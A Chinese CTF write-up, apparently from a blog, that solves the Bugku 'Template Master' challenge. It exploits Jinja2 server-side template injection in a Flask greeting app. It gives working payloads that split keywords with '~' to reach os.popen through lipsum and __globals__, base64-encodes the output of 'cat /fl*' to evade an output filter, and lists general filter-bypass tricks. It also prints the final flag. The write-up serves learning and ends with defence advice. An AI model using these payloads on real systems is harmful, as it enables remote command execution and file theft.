---
title: "【web】bugku-template Master"
date: 2026-12-11 13:17:00
tags:
  - CTF
  - web
  - Jinja2
categories: CTF
---

> 一个“个性化问候语生成器”，输入名字就返回问候语。题目说输入和输出都做了安全检查，最后还是靠 Jinja2 模板注入把 `/flag` 读了出来。

{% raw %}

## 一、题目信息

| 项目 | 内容 |
|---|---|
| 题目名 | Template Master |
| 分类 | WEB / SSTI |
| 靶机 | `http://160.202.254.160:12736` |
| 指纹 | `Werkzeug/3.1.8`、`Python/3.11.16`、Flask |
| flag 格式 | `flag{}` |
| 最终 flag | `flag{db22b17449d792ff40058a874597b820}` |

## 二、题目长什么样

页面是一个“个性化问候语生成器”：输入名字，返回 `Hello, 名字!`。

页面底部写着“本站对输入与输出均执行安全检查”，说明它做了两层 WAF：

- 输入层：关键字黑名单
- 输出层：渲染结果敏感词检查

---

## 三、解题思路总览

1. 用算术探针确认模板注入
2. 摸清输入黑名单，找没被禁的入口对象
3. 用 Jinja2 的 `~` 拼接拆关键字，绕过黑名单
4. 执行命令后，输出用 base64 编码绕过输出检查
5. 解码拿 flag

---

## 四、复现步骤

### 4.1 算术探针

```bash
curl -s -X POST --data-urlencode "name=test" http://160.202.254.160:12736/
# <pre>Hello, test!</pre>

curl -s -X POST --data-urlencode "name={{7*7}}" http://160.202.254.160:12736/
# <pre>Hello, 49!</pre>
```

`{{7*7}}` 被算成 `49`，确认是服务端模板注入。

### 4.2 摸输入黑名单

| 输入 | 返回 |
|---|---|
| `{{ ''.__class__ }}` | 输入 WAF 拦截：检测到危险关键字 `__class__` |
| `{{ config }}` | 输入 WAF 拦截：`config` |
| `{{ request }}` | 输入 WAF 拦截：`request` |
| `{{ ''\|attr('x') }}` | 正常渲染（`\|attr()` 可用） |
| `{{ lipsum }}` | 正常，返回 function repr |

结论：

- `.` 被禁，属性访问要改用 `|attr('...')`
- `__class__`、`config`、`request` 这些常用入口被禁
- Jinja2 全局函数 `lipsum` 还在，可以拿它当入口

### 4.3 从 lipsum 进 globals

```bash
# 拿 jinja2.utils 模块的 globals 字典（关键字用 ~ 拆开）
name={{ lipsum|attr('__glo'~'bals__') }}

# 从 globals 里取 os 模块
name={{ lipsum|attr('__glo'~'bals__')|attr('__getitem__')('o'~'s') }}
# Hello, <module 'os' (frozen)>
```

这里用到了两个替换：

- `__globals__` 拆成 `'__glo'~'bals__'`
- `os` 拆成 `'o'~'s'`

### 4.4 执行命令

```bash
name={{ lipsum|attr('__glo'~'bals__')|attr('__getitem__')('o'~'s')|attr('po'~'pen')('cat /fl*')|attr('re'~'ad')() }}
```

这一步会踩两个坑：

1. 输入 WAF 还拦 `read`，所以 `read` 要写成 `'re'~'ad'`
2. 输出 WAF 拦 `flag`，直接 `cat` 会在“渲染结果”检查时被拦

改成通配符 + base64 外带：

```bash
name={{ lipsum|attr('__glo'~'bals__')|attr('__getitem__')('o'~'s')|attr('po'~'pen')('cat /fl*|base64')|attr('re'~'ad')() }}
```

返回：

```text
ZmxhZ3tkYjIyYjE3NDQ5ZDc5MmZmNDAwNThhODc0NTk3YjgyMH0K
```

### 4.5 解码拿 flag

```bash
echo ZmxhZ3tkYjIyYjE3NDQ5ZDc5MmZmNDAwNThhODc0NTk3YjgyMH0K | base64 -d
# flag{db22b17449d792ff40058a874597b820}
```

---

## 五、小知识点

### 5.1 SSTI 是什么

SSTI（Server-Side Template Injection，服务端模板注入）是用户输入被当成模板代码执行，而不是当成普通字符串。

和 XSS 的区别：

- XSS 在浏览器端执行
- SSTI 在服务端执行，能读文件、执行命令，危害更大

### 5.2 常见探针

| 引擎 | 探针 |
|---|---|
| Jinja2 / Twig | `{{7*7}}` |
| Java EL | `${7*7}` |
| Freemarker | `<#assign x=7*7>${x}` |
| Smarty | `{7*7}` |
| Ruby ERB | `<%= 7*7 %>` |

`{{7*7}}` 返回 49 基本可以锁定 Jinja2 或 Twig，再结合 `{{7*'7'}}` 区分：Jinja2 返回 `7777777`，Twig 返回 `49`。

### 5.3 Jinja2 常见利用链

```text
__class__ → __mro__ → __subclasses__() → 找 os / subprocess
__globals__ → __builtins__ → __import__('os').popen(...)
lipsum / cycler / joiner / namespace → __globals__ → os
config / request / url_for / get_flashed_messages（Flask 特有）
```

这题因为 `__class__`、`config`、`request` 都被禁，选了 `lipsum` 这条相对干净的链。

### 5.4 过滤绕过手法

| 手法 | 例子 |
|---|---|
| `\|attr()` 代替点号 | `x\|attr('__class__')` |
| `~` 拼接字符串 | `'__glo'~'bals__'` |
| `[]` 下标取键 | `x['os']` |
| `\|string` 转字符串 | `x\|string` |
| 十六进制 / `char()` | 用于过滤引号、特殊字符 |
| request 传参 | `{{request.args.a}}`，把 payload 拆到 URL 里 |

### 5.5 输出绕过

输出检查只看渲染结果，所以可以把结果换一种形式带出来：

- `|base64` / 自己调 `base64` 命令
- 反转：`rev`
- 只取片段、加分隔符
- 十六进制编码

本题用 `cat /fl*|base64`，路径用通配符躲开输入检查，结果用 base64 躲开输出检查。

### 5.6 防御要点

- 不要用 `render_template_string` 拼接用户输入
- 必须动态渲染时用 `SandboxedEnvironment`
- 输入用白名单，不要只靠黑名单
- 输出检查不能替代根本修复

---

## 六、踩坑记录

1. 在网页输入框里只填 `{{ ... }}`，不要带 `name=` 前缀，否则会被当成普通名字。
2. 输入黑名单和输出检查是两套规则：`read` 是输入被拦，`flag` 是输出被拦，不能只改一处。
3. 页面 UTF-8 在部分终端里显示乱码，不影响提交和结果。
4. 用 `{{ lipsum }}` 看到的是函数对象，说明 `lipsum` 是 Jinja2 全局，可直接链到 `__globals__`。

---

## 七、答案

```text
flag{db22b17449d792ff40058a874597b820}
```

{% endraw %}
